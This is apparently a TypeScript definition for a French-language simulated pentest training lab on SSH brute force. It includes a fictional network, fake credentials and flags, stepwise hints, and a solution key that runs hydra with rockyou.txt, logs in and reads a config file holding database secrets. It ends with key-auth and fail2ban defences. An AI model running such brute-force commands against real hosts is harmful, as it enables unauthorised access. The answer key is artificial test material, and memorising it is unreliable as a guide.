import type { LabDefinition, Network } from "../engine/types";

const TARGET = "10.0.0.5";

const vfs: Record<string, string> = {
  "/etc/passwd": ["root:x:0:0:root:/root:/bin/bash", "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin", "admin:x:1000:1000:admin:/home/admin:/bin/bash"].join("\n"),
  "/etc/hostname": "web01",
  "/home/admin/.bash_history": ["ls", "cd /var/www/html", "cat config.php", "sudo -l", "exit"].join("\n"),
  "/home/admin/user.txt": "HKX{acces_ssh_par_mot_de_passe_faible}",
  "/home/admin/notes.md": "Penser à migrer vers l'authentification par clé. Mot de passe actuel trop simple…",
  "/var/www/html/config.php": ["<?php", "// Connexion base de données", "$DB_HOST = 'db01.corp.lab';", "$DB_USER = 'shop';", "$DB_PASS = 'Sh0p-Pr0d-2024!';", "$DB_NAME = 'shopdb';"].join("\n"),
  "/root/root.txt": "HKX{racine_inaccessible_sans_elevation}",
};

const network: Network = {
  segments: [
    { id: "ext", label: "Attaquant", cidr: "10.0.0.66/32", x: 3, y: 40, w: 18, h: 22 },
    { id: "lan", label: "LAN — 10.0.0.0/24", cidr: "10.0.0.0/24", x: 28, y: 12, w: 68, h: 76 },
  ],
  links: [
    { from: "10.0.0.66", to: "10.0.0.1" },
    { from: "10.0.0.1", to: "10.0.0.5" },
  ],
  hosts: [
    { ip: "10.0.0.66", hostname: "kali", role: "attacker", os: "Kali Linux", segment: "ext", x: 11, y: 50, ports: [] },
    { ip: "10.0.0.1", hostname: "gw.corp.lab", role: "router", os: "VyOS", segment: "lan", x: 40, y: 50, ports: [{ port: 22, service: "ssh", version: "OpenSSH 8.9" }] },
    {
      ip: TARGET,
      hostname: "web01.corp.lab",
      role: "web",
      os: "Ubuntu 22.04",
      segment: "lan",
      x: 72,
      y: 50,
      mac: "00:0c:29:aa:bb:05",
      ports: [
        { port: 22, service: "ssh", version: "OpenSSH 8.9p1", banner: "SSH-2.0-OpenSSH_8.9p1 Ubuntu" },
        { port: 80, service: "http", version: "Apache 2.4.52" },
      ],
      creds: [{ service: "ssh", user: "admin", password: "soleil" }],
      files: vfs,
    },
  ],
};

export const sshBruteLab: LabDefinition = {
  slug: "ssh-bruteforce",
  title: "Brute force SSH (hydra)",
  category: "Infra",
  difficulty: "Intermédiaire",
  duration: 15,
  summary: "Cassez un mot de passe SSH faible avec hydra, ouvrez une session, récupérez le drapeau et des secrets — puis basculez vers l'authentification par clé.",
  tags: ["authentification", "SSH", "hydra", "CWE-307"],
  cwe: "CWE-307",
  briefing: {
    context: "Le serveur web01 (10.0.0.5) expose SSH avec un compte « admin » dont le mot de passe est faible.",
    mission: "Trouver le mot de passe avec hydra, vous connecter en SSH, lire le drapeau utilisateur et le fichier de configuration, puis activer l'authentification par clé.",
    target: `${TARGET} (web01) — port 22`,
    tools: ["hydra", "ssh", "nmap", "defense"],
  },
  network,
  panels: ["topology", "serverlog", "inventory"],
  commands: ["hydra", "ssh", "nmap", "ping", "nc"],
  serverLogTitle: "auth.log (web01)",
  steps: [
    { flag: `cracked:${TARGET}:ssh`, title: "Casser le mot de passe SSH", detail: "Utiliser hydra avec une liste de mots de passe.", hint: `hydra -l admin -P rockyou.txt ${TARGET} ssh` },
    { flag: `ssh:${TARGET}`, title: "Ouvrir une session SSH", detail: "Se connecter avec les identifiants trouvés.", hint: `ssh admin@${TARGET} (mot de passe : soleil)` },
    { flag: "read:/home/admin/user.txt", title: "Lire le drapeau utilisateur", detail: "cat sur le fichier user.txt du home.", hint: "cat user.txt (vous êtes dans /home/admin)" },
    { flag: "read:/var/www/html/config.php", title: "Récupérer les secrets applicatifs", detail: "Lire la configuration du site.", hint: "cat /var/www/html/config.php" },
    { flag: "defended", title: "Désactiver l'authentification par mot de passe", detail: "hydra échoue alors.", hint: "defense on key-auth, puis relancez hydra.", defense: true },
  ],
  defenses: [
    {
      id: "key-auth",
      title: "Authentification par clé + fail2ban",
      description: "Désactiver le login par mot de passe (clés uniquement) et bannir les IP après quelques échecs rend le brute force inopérant.",
      snippet: {
        lang: "bash",
        code: `# /etc/ssh/sshd_config
PasswordAuthentication no
PubkeyAuthentication yes

# fail2ban : bannir après 5 échecs
[sshd]
enabled = true
maxretry = 5`,
      },
    },
  ],
  explanation: {
    how: [
      "Un compte SSH accepte l'authentification par mot de passe, et ce mot de passe est faible.",
      "hydra essaie une liste de mots de passe courants jusqu'à trouver le bon.",
      "Une fois connecté, l'attaquant dispose d'un accès shell et peut lire des secrets.",
    ],
    impact: ["Prise de contrôle du serveur, vol d'identifiants de base de données, rebond vers d'autres machines."],
    remediation: [
      "Authentification par clé publique, login par mot de passe désactivé.",
      "fail2ban / limitation des tentatives, MFA.",
      "Mots de passe robustes et uniques, surveillance d'auth.log.",
    ],
    references: [
      { label: "CWE-307 — Improper Restriction of Auth Attempts", url: "https://cwe.mitre.org/data/definitions/307.html" },
      { label: "OpenSSH — Hardening", url: "https://www.openssh.com/manual.html" },
    ],
  },
  motd: [`HACKINX — lab « Brute force SSH ». Cible : web01 (${TARGET}).`, "Astuce : la liste rockyou.txt est dans votre dossier (cat rockyou.txt)."],
  quiz: "infra",
  solution: [
    `hydra -l admin -P rockyou.txt ${TARGET} ssh`,
    `ssh admin@${TARGET}`,
    "soleil",
    "cat user.txt",
    "cat /var/www/html/config.php",
    "exit",
    "defense on key-auth",
    `hydra -l admin -P rockyou.txt ${TARGET} ssh`,
  ],
};
